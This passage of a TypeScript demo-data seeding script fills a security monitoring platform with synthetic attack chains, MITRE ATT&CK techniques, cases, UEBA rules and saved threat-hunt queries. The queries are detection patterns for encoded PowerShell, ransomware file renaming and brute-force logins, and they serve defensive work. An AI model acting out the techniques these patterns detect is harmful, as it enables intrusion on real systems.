    eventsDropped: randInt(0, 200),
    errorMessage: i === 4 ? "TLS handshake failed (demo)" : null,
  }));
  await db.insert(logIngestionSources).values(srcRows as any).onConflictDoNothing();

  // ── network_assets ────────────────────────────────────────────────────────
  const assetRows = hosts.map((h, i) => ({
    tenantId,
    name: h,
    assetType: pick(["server", "workstation", "firewall", "domain_controller", "database"]),
    ipAddress: randIp("10.0." + (i % 3 + 1)),
    hostname: `${h}.corp.example`,
    operatingSystem: pick(["Ubuntu 22.04", "Windows Server 2022", "Windows 11", "RHEL 9"]),
    criticality: pick(["low", "medium", "high", "critical"]),
    status: "active",
    department: pick(["Finance", "Engineering", "IT", "Marketing"]),
    lastSeen: new Date(now - randInt(0, 3600000)),
  }));
  await db.insert(networkAssets).values(assetRows as any).onConflictDoNothing();

  // ── attack_chains (SOC command center / attack-chain dashboard) ────────────
  // observedTechniques and predictedNextTactics MUST be arrays of objects (the
  // attack-chains UI reads tech.evidence / pred.defenseRecommendations) — not
  // bare strings, or the page crashes.
  const techMeta: Record<string, { tactic: string; name: string }> = {
    "T1110.001": { tactic: "credential-access", name: "Password Guessing" },
    "T1021.001": { tactic: "lateral-movement", name: "Remote Desktop Protocol" },
    "T1566.001": { tactic: "initial-access", name: "Spearphishing Attachment" },
    "T1059.001": { tactic: "execution", name: "PowerShell" },
    "T1486":     { tactic: "impact", name: "Data Encrypted for Impact" },
    "T1530":     { tactic: "collection", name: "Data from Cloud Storage" },
    "T1052.001": { tactic: "exfiltration", name: "Exfiltration over USB" },
    "T1071.001": { tactic: "command-and-control", name: "Web Protocols" },
  };
  const tacticNames: Record<string, string> = {
    "privilege-escalation": "Privilege Escalation", "persistence": "Persistence",
    "impact": "Impact", "exfiltration": "Exfiltration", "lateral-movement": "Lateral Movement",
  };
  const defensesFor: Record<string, string[]> = {
    "privilege-escalation": ["Enforce least-privilege", "Monitor for token manipulation"],
    "persistence": ["Audit scheduled tasks/services", "Alert on new autoruns"],
    "impact": ["Verify offline backups", "Isolate affected hosts"],
    "exfiltration": ["Enable DLP egress rules", "Throttle large outbound transfers"],
    "lateral-movement": ["Segment the network", "Require MFA for RDP/SSH"],
  };
  const chainDefs = [
    { name: "SSH Brute Force → Lateral Movement", tactics: ["credential-access", "lateral-movement"], techs: ["T1110.001", "T1021.001"], next: ["privilege-escalation", "persistence"], profile: "opportunistic", progress: 40 },
    { name: "Phishing → Ransomware Deployment", tactics: ["initial-access", "execution", "impact"], techs: ["T1566.001", "T1059.001", "T1486"], next: ["impact", "persistence"], profile: "organized_crime", progress: 80 },
    { name: "Insider Data Exfiltration", tactics: ["collection", "exfiltration"], techs: ["T1530", "T1052.001"], next: ["exfiltration"], profile: "insider", progress: 60 },
    { name: "C2 Beacon Cluster", tactics: ["command-and-control"], techs: ["T1071.001"], next: ["lateral-movement", "impact"], profile: "nation_state", progress: 30 },
  ];
  const chainRows = chainDefs.map((c) => {
    const first = new Date(now - randInt(2, 24) * 3600000);
    const last = new Date(now - randInt(0, 2) * 3600000);
    return {
      tenantId,
      chainName: c.name,
      status: pick(["active", "monitoring"]) as "active" | "monitoring",
      confidence: Number((Math.random() * 0.4 + 0.55).toFixed(2)),
      observedTactics: c.tactics,
      observedTechniques: c.techs.map((t) => ({
        tacticId: techMeta[t]?.tactic ?? "execution",
        techniqueId: t,
        techniqueName: techMeta[t]?.name ?? t,
        firstSeen: first.toISOString(),
        lastSeen: last.toISOString(),
        evidence: [`demo:${t}:${randInt(1000, 9999)}`],
      })),
      predictedNextTactics: c.next.map((tac, i) => ({
        tacticId: tac,
        tacticName: tacticNames[tac] ?? tac,
        probability: Math.max(15, 80 - i * 25),
        reasoning: `Common follow-on after ${c.tactics[c.tactics.length - 1]}`,
        defenseRecommendations: defensesFor[tac] ?? ["Review related detections"],
      })),
      sourceIps: [randExternalIp(), randExternalIp()],
      targetAssets: [pick(hosts), pick(hosts)],
      alertIds: [],
      attackerProfile: c.profile as any,
      killChainProgress: c.progress,
      firstObservedAt: first,
      lastActivityAt: last,
    };
  });
  try {
    await ensureAttackChainsTable(); // table is created lazily by the analyzer cycle
    await db.insert(attackChains).values(chainRows as any).onConflictDoNothing();
  } catch (e: any) { log.warn(`attack_chains seed skipped: ${e?.message ?? String(e)}`); }

  // ── cases (case management) ────────────────────────────────────────────────
  const caseRows = Array.from({ length: 6 }, (_, i) => {
    const sev = pick(["critical", "high", "medium", "low"]);
    return {
      tenantId,
      title: `${pick(["Investigate", "Triage", "Contain", "Review"]) } ${pick(["ransomware activity", "brute-force source", "insider access", "phishing campaign", "C2 traffic"]) } #${1000 + i}`,
      description: "Demo case generated for evaluation.",
      status: pick(["open", "in_progress", "pending", "resolved"]) as any,
      priority: sev as any,
      severity: sev as any,
      category: pick(["malware", "intrusion", "data_breach", "policy"]),
      tags: ["demo"],
      evidenceCount: randInt(0, 8),
      activityCount: randInt(1, 15),
    };
  });
  try { await db.insert(cases).values(caseRows as any).onConflictDoNothing(); }
  catch (e: any) { log.warn(`cases seed skipped: ${e?.message ?? String(e)}`); }

  // ── saved hunts + saved searches (threat hunting) ──────────────────────────
  const huntDefs = [
    { name: "Failed logins then success from same IP", query: "authentication | stats count by sourceIp | where count > 10" },
    { name: "Rare outbound ports", query: "network | where port not in (80,443,53) | stats count by destinationIp" },
    { name: "Encoded PowerShell", query: "process_execution | search message=\"powershell* -enc*\"" },
    { name: "Mass file rename (ransomware)", query: "file_system | search message=\"*.locked\" | stats count by source" },
  ];
  try {
    await db.insert(savedHunts).values(huntDefs.map((h) => ({
      tenantId, name: h.name, description: "Demo hunt", query: h.query,
      tags: ["demo"], lastRunAt: new Date(now - randInt(1, 48) * 3600000), lastRunCount: randInt(0, 50), isActive: true,
    })) as any).onConflictDoNothing();
    await db.insert(savedSearches).values(huntDefs.map((h) => ({
      tenantId, name: h.name, query: h.query, description: "Demo saved search",
      tags: ["demo"], runCount: randInt(1, 30), lastRunAt: new Date(now - randInt(1, 48) * 3600000), lastRunResults: randInt(0, 200),
    })) as any).onConflictDoNothing();
  } catch (e: any) { log.warn(`hunts/searches seed skipped: ${e?.message ?? String(e)}`); }

  log.info("Seeded supporting telemetry", {
    logins: logins.length, audits: audits.length, sources: srcRows.length, assets: assetRows.length,
    chains: chainRows.length, cases: caseRows.length, hunts: huntDefs.length,
  });
}

/**
 * Main seeding entry point
 */
export async function seedDemoData(opts: SeedOptions): Promise<{
  scenarios: string[];
  totals: { logs: number; alerts: number; offenses: number };
}> {
  const scenarios: string[] = [];
  const totals = { logs: 0, alerts: 0, offenses: 0 };
  const which = opts.scenario || "all";

  log.info("Seeding demo data", { tenantId: opts.tenantId, scenario: which });

  if (which === "all" || which === "ssh_brute_force") {
    const r = await seedSshBruteForce(opts.tenantId);
    scenarios.push("SSH Brute Force → Compromise");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "ransomware") {
    const r = await seedRansomware(opts.tenantId);
    scenarios.push("Ransomware: Mass File Encryption");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "insider_threat") {
    const r = await seedInsiderThreat(opts.tenantId);
    scenarios.push("Insider Threat: Anomalous Data Access");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  // Broad randomized noise so every page/engine has data. Seeded MITRE
  // techniques must exist first for coverage mapping, so run after them below
  // is not required — random alerts reference technique IDs by string.
  if (which === "all" || which === "random") {
    const r = await seedRandomActivity(opts.tenantId);
    scenarios.push("Randomized Activity (broad coverage)");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  await seedMitreTechniques();
  await seedComplianceFrameworks(opts.tenantId);
  await seedUebaRiskRules(opts.tenantId);
  // Login/audit events, log sources and assets so the security, source-health
  // and asset dashboard modules light up too.
  try {
    await seedSupportingTelemetry(opts.tenantId);
  } catch (err: any) {
    log.warn(`Supporting telemetry seed skipped: ${err?.message ?? String(err)}`);
  }

  // Run the real causality/attack-chain engine over the freshly seeded alerts,
  // anomalies and logs so attack chains and the unified timeline populate too.
  // Best-effort — never fail the seed if the engine has nothing to chain yet.
  try {
    const causal = await runCausalityAnalysis(opts.tenantId);
    log.info("Causality analysis over demo data", causal);
  } catch (err: any) {
    log.warn(`Causality analysis skipped: ${err?.message ?? String(err)}`);
  }

  log.info("Demo data seeded", totals);
  return { scenarios, totals };
}

async function seedMitreTechniques(): Promise<void> {
  const existing = await db.select({ id: mitreAttackTechniques.id }).from(mitreAttackTechniques).limit(1);
  if (existing.length > 0) return; // Already seeded

  const techniques = [
    { id: "T1566", name: "Phishing", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may send phishing messages to gain access to victim systems." },
    { id: "T1566.001", name: "Spearphishing Attachment", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: true, parentTechniqueId: "T1566", description: "Adversaries may send spearphishing emails with a malicious attachment." },
    { id: "T1078", name: "Valid Accounts", tacticIds: ["initial-access","persistence","privilege-escalation","defense-evasion"], tacticNames: ["Initial Access","Persistence","Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may obtain and abuse credentials of existing accounts." },
    { id: "T1059", name: "Command and Scripting Interpreter", tacticIds: ["execution"], tacticNames: ["Execution"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may abuse command and script interpreters to execute commands." },
    { id: "T1059.001", name: "PowerShell", tacticIds: ["execution"], tacticNames: ["Execution"], platforms: ["Windows"], isSubtechnique: true, parentTechniqueId: "T1059", description: "Adversaries may abuse PowerShell commands and scripts." },
    { id: "T1055", name: "Process Injection", tacticIds: ["privilege-escalation","defense-evasion"], tacticNames: ["Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may inject code into processes to evade process-based defenses." },
    { id: "T1110", name: "Brute Force", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may use brute force techniques to gain access to accounts." },
    { id: "T1110.001", name: "Password Guessing", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: true, parentTechniqueId: "T1110", description: "Adversaries with no prior knowledge of legitimate credentials may guess passwords." },
    { id: "T1110.003", name: "Password Spraying", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: true, parentTechniqueId: "T1110", description: "Adversaries may use a single or small list of commonly used passwords against many accounts." },
    { id: "T1003", name: "OS Credential Dumping", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to dump credentials to obtain account login and credential material." },
    { id: "T1021", name: "Remote Services", tacticIds: ["lateral-movement"], tacticNames: ["Lateral Movement"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may use valid accounts to log into a service specifically designed to accept remote connections." },
    { id: "T1021.001", name: "Remote Desktop Protocol", tacticIds: ["lateral-movement"], tacticNames: ["Lateral Movement"], platforms: ["Windows"], isSubtechnique: true, parentTechniqueId: "T1021", description: "Adversaries may use valid accounts to log into a computer using the Remote Desktop Protocol." },
    { id: "T1486", name: "Data Encrypted for Impact", tacticIds: ["impact"], tacticNames: ["Impact"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may encrypt data on target systems to interrupt availability." },
    { id: "T1041", name: "Exfiltration Over C2 Channel", tacticIds: ["exfiltration"], tacticNames: ["Exfiltration"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may steal data by exfiltrating it over an existing command and control channel." },
    { id: "T1071", name: "Application Layer Protocol", tacticIds: ["command-and-control"], tacticNames: ["Command and Control"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may communicate using application layer protocols to avoid detection." },
    { id: "T1083", name: "File and Directory Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may enumerate files and directories to find specific files of interest." },
    { id: "T1082", name: "System Information Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get detailed information about the operating system." },
    { id: "T1057", name: "Process Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get information about running processes on a system." },
    { id: "T1053", name: "Scheduled Task/Job", tacticIds: ["execution","persistence","privilege-escalation"], tacticNames: ["Execution","Persistence","Privilege Escalation"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may abuse task scheduling functionality to facilitate initial or recurring execution." },
    { id: "T1190", name: "Exploit Public-Facing Application", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux","Network"], isSubtechnique: false, description: "Adversaries may attempt to exploit a weakness in an Internet-facing host or system." },
    { id: "T1040", name: "Network Sniffing", tacticIds: ["credential-access","discovery"], tacticNames: ["Credential Access","Discovery"], platforms: ["Windows","macOS","Linux","Network"], isSubtechnique: false, description: "Adversaries may sniff network traffic to capture information about an environment." },
    { id: "T1046", name: "Network Service Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get a listing of services running on remote hosts." },
    { id: "T1136", name: "Create Account", tacticIds: ["persistence"], tacticNames: ["Persistence"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may create an account to maintain access to victim systems." },
    { id: "T1098", name: "Account Manipulation", tacticIds: ["persistence","privilege-escalation"], tacticNames: ["Persistence","Privilege Escalation"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may manipulate accounts to maintain access to victim systems." },
    { id: "T1562", name: "Impair Defenses", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may maliciously modify components of a victim environment to hinder defensive mechanisms." },
    { id: "T1027", name: "Obfuscated Files or Information", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to make an executable or file difficult to discover or analyze." },
    { id: "T1548", name: "Abuse Elevation Control Mechanism", tacticIds: ["privilege-escalation","defense-evasion"], tacticNames: ["Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may circumvent mechanisms designed to control elevated privileges." },
    { id: "T1560", name: "Archive Collected Data", tacticIds: ["collection"], tacticNames: ["Collection"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may compress and/or encrypt data that is collected prior to exfiltration." },
    { id: "T1036", name: "Masquerading", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to manipulate features of their artifacts to make them appear legitimate." },
    { id: "T1070", name: "Indicator Removal", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may delete or modify artifacts generated within systems to remove evidence." },
  ];

  await db.insert(mitreAttackTechniques).values(techniques).onConflictDoNothing();
  log.info("Seeded MITRE ATT&CK techniques", { count: techniques.length });
}

async function seedComplianceFrameworks(tenantId: string): Promise<void> {
  const existing = await db.select({ id: complianceFrameworks.id })
    .from(complianceFrameworks)
    .where(eq(complianceFrameworks.tenantId, tenantId))
    .limit(1);
  if (existing.length > 0) return;

  const frameworks = [
    { name: "ISO 27001", description: "Information security management systems standard", version: "2022", tenantId, controls: [] as any[] },
    { name: "NIST CSF", description: "NIST Cybersecurity Framework", version: "1.1", tenantId, controls: [] as any[] },
    { name: "PCI DSS", description: "Payment Card Industry Data Security Standard", version: "4.0", tenantId, controls: [] as any[] },
    { name: "SOC 2", description: "Service Organization Control 2 standard", version: "Type II", tenantId, controls: [] as any[] },
    { name: "HIPAA", description: "Health Insurance Portability and Accountability Act", version: "2023", tenantId, controls: [] as any[] },
  ];
  await db.insert(complianceFrameworks).values(frameworks).onConflictDoNothing();
  log.info("Seeded compliance frameworks", { count: frameworks.length });
}

async function seedUebaRiskRules(tenantId: string): Promise<void> {
  const existing = await db.select({ id: uebaRiskRules.id })
    .from(uebaRiskRules)
    .where(eq(uebaRiskRules.tenantId, tenantId))
    .limit(1);
  if (existing.length > 0) return;

  const rules = [
    { name: "After-hours Login", description: "Login outside normal business hours (9PM-6AM)", ruleCategory: "authentication" as const, isEnabled: true, conditions: { timeRange: "21:00-06:00" }, riskScoreImpact: 40, anomalyType: "after_hours_login", anomalySeverity: "medium" as const, tenantId, isSystemRule: true },
    { name: "Mass File Access", description: "Accessing more than 100 files in 10 minutes", ruleCategory: "data_access" as const, isEnabled: true, conditions: { threshold: 100, timeWindowMinutes: 10 }, riskScoreImpact: 60, anomalyType: "mass_file_access", anomalySeverity: "high" as const, tenantId, isSystemRule: true },
    { name: "Privilege Escalation Attempt", description: "Repeated failed privilege escalation", ruleCategory: "privilege" as const, isEnabled: true, conditions: { failCount: 3, timeWindowMinutes: 5 }, riskScoreImpact: 75, anomalyType: "privilege_escalation", anomalySeverity: "high" as const, tenantId, isSystemRule: true },
    { name: "Unusual Location Login", description: "Login from an unusual geographic location", ruleCategory: "location" as const, isEnabled: true, conditions: {}, riskScoreImpact: 55, anomalyType: "unusual_location", anomalySeverity: "medium" as const, tenantId, isSystemRule: true },
    { name: "Lateral Movement Indicator", description: "Access to multiple systems in a short time", ruleCategory: "behavior" as const, isEnabled: true, conditions: { systemCount: 5, timeWindowMinutes: 30 }, riskScoreImpact: 80, anomalyType: "lateral_movement", anomalySeverity: "critical" as const, tenantId, isSystemRule: true },
  ];
  await db.insert(uebaRiskRules).values(rules).onConflictDoNothing();
  log.info("Seeded UEBA risk rules", { count: rules.length });
}
